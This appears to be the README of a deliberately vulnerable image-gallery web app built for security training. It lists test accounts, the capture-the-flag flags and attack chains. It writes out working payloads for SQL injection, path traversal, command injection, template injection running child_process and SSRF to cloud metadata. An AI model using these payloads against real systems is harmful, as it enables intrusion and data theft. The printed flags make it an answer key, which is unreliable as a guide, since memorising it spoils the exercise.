# VulnGallery - Vulnerable Image Gallery

A deliberately vulnerable web application for learning about web security vulnerabilities.

**FOR EDUCATIONAL PURPOSES ONLY - DO NOT DEPLOY IN PRODUCTION**

## Quick Start

```bash
# Build and start all services
docker-compose up --build

# Access the application
http://localhost

# (Optional) Start with Adminer for DB access
docker-compose --profile debug up --build
# Adminer: http://localhost:8080
```

## Architecture

```
┌─────────────────────────────────────────────────────┐
│                   Docker Network                     │
├─────────────────────────────────────────────────────┤
│  ┌─────────┐    ┌─────────┐    ┌──────────────┐    │
│  │  Nginx  │───▶│   App   │───▶│  PostgreSQL  │    │
│  │  :80    │    │  :3000  │    │    :5432     │    │
│  └─────────┘    └─────────┘    └──────────────┘    │
│                                                      │
│  ┌─────────┐                                        │
│  │ Adminer │ (optional, --profile debug)            │
│  │  :8080  │                                        │
│  └─────────┘                                        │
└─────────────────────────────────────────────────────┘
```

## Test Accounts

| Username  | Password              | Role  |
|-----------|----------------------|-------|
| guest     | guest123             | user  |
| user      | user123              | user  |
| admin     | sup3r_s3cr3t_4dm1n_p4ss! | admin |

## Vulnerabilities

### 1. SQL Injection (Easy)
- **Location**: Login (`/login`), Register (`/register`), Search (`/search`)
- **Type**: Authentication bypass, UNION-based extraction
- **Goal**: Access admin panel, extract secrets from database

**Examples:**
```sql
-- Login bypass
Username: admin' --
Password: anything

-- UNION injection in search
' UNION SELECT id::text,name,value,null FROM secrets --

-- Get all users with passwords
' UNION SELECT username,password,email,role FROM users --
```

### 2. Path Traversal (Medium)
- **Location**: `/gallery/download`, `/gallery/view`, `/gallery/list`
- **Type**: Local File Inclusion
- **Goal**: Read sensitive files from the system

**Examples:**
```
/gallery/view?file=../../../etc/passwd
/gallery/view?file=../../../flag.txt
/gallery/view?file=../../../etc/app/master.conf
/gallery/download?file=../../.env (if it existed)
/gallery/list?dir=../../../etc
```

### 3. Command Injection (Hard)
- **Location**: `/image/metadata`, `/image/convert`
- **Type**: OS Command Injection
- **Goal**: Execute arbitrary commands, read flags

**Examples:**
```bash
# Via metadata endpoint
/image/metadata?file=test.jpg;cat /flag.txt
/image/metadata?file=test.jpg|env
/image/metadata?file=;id;whoami

# Via convert endpoint (POST)
POST /image/convert
{"input":"x","output":"y","options":"; cat /flag.txt"}
```

### 4. Server-Side Template Injection - SSTI (Hard)
- **Location**: `/admin/template`
- **Type**: EJS Template Injection
- **Goal**: Read environment variables, execute code

**Examples:**
```
/admin/template?greeting=<%= process.env.SECRET_KEY %>
/admin/template?greeting=<%= process.env.ADMIN_TOKEN %>
/admin/template?greeting=<%= require('child_process').execSync('cat /flag.txt') %>
```

### 5. SSRF - Server-Side Request Forgery (Medium)
- **Location**: `/api/fetch`, `/api/webhook`, `/api/preview`
- **Type**: Internal service access
- **Goal**: Access internal APIs and services

**Examples:**
```
# Access internal API
/api/fetch?url=http://app:3000/api/internal/flag
/api/fetch?url=http://app:3000/api/internal/config

# File protocol
/api/preview?url=file:///etc/passwd
/api/preview?url=file:///flag.txt

# Cloud metadata (if deployed)
/api/fetch?url=http://169.254.169.254/latest/meta-data/
```

### 6. Information Disclosure
- **Location**: `/debug`, `/api/health`, `/admin/config`, `/nginx_status`
- **Type**: Sensitive data exposure
- **Goal**: Gather information for further attacks

## Flags

| Flag | Location | Difficulty |
|------|----------|------------|
| `FLAG{sql_1nj3ct10n_m4st3r}` | Database `secrets` table | Easy |
| `FLAG{s3cr3ts_t4bl3_f0und}` | Database `secrets` table | Easy |
| `FLAG{4p1_k3ys_3xp0s3d}` | Database `api_keys` table | Easy |
| `FLAG{3nv_l34k_1s_d4ng3r0us}` | Environment variable `SECRET_KEY` | Medium |
| `FLAG{4dm1n_t0k3n_3xp0s3d}` | Environment variable `ADMIN_TOKEN` | Medium |
| `FLAG{d0ck3r_f1l3_syst3m_4cc3ss}` | File `/flag.txt` | Medium |
| `FLAG{m4st3r_k3y_f0und}` | File `/etc/app/master.conf` | Medium |
| `FLAG{ssrf_t0_1nt3rn4l_4p1}` | Internal API `/api/internal/flag` | Hard |
| `FLAG{1nt3rn4l_c0nf1g_l34k}` | Internal API `/api/internal/config` | Hard |

## Attack Chains

### Chain 1: SQL Injection → Admin Access → Full Control
1. Use SQL injection to bypass login as admin
2. Access `/admin/config` to see all env vars
3. Use `/admin/query` to execute any SQL

### Chain 2: Path Traversal → Credential Discovery
1. Read `/etc/passwd` to enumerate users
2. Read `/flag.txt` for first flag
3. Read `/etc/app/master.conf` for another flag

### Chain 3: SSRF → Internal Service Discovery
1. Use `/api/fetch` to scan internal network
2. Access `http://app:3000/api/internal/flag`
3. Access `http://postgres:5432` info

### Chain 4: Command Injection → Full RCE
1. Upload any image
2. Use `/image/metadata?file=x;whoami` to test
3. Execute `cat /flag.txt` or `env` for flags

## Cleanup

```bash
# Stop and remove containers
docker-compose down

# Remove volumes (database data)
docker-compose down -v

# Full cleanup
docker-compose down -v --rmi all
```

## Disclaimer

This application is intentionally vulnerable and is meant for educational purposes only. Do not deploy this application on any public-facing server. The vulnerabilities in this application are real and can be exploited. Use responsibly and only in controlled environments.
